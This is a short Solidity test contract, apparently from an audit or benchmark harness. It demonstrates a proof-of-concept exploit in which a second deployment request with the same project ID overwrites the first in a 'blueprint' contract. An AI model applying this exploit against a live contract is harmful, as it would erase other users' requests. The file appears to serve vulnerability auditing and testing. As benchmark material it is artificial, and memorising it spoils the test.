// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        bytes32 pid = keccak256("project-l10");
        string memory base64Proposal = "proposal";
        string memory serverURL1 = "url1";
        string memory serverURL2 = "url2";

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL1);

        // Advance to next block
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 1);

        // Attempt second request with same projectId but different serverURL
        vm.prank(user);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL2);

        // If we reach here, the second call succeeded (vulnerability exists).
        // Assert that the first request is lost from project info.
        (, , bytes32[] memory list) = blueprint.getProjectInfo(pid);
        assertEq(list.length, 1, "expected only second request in project info");
        assertEq(list[0], req2, "expected second request id");
        assertTrue(req1 != req2, "request ids should differ");
    }
}
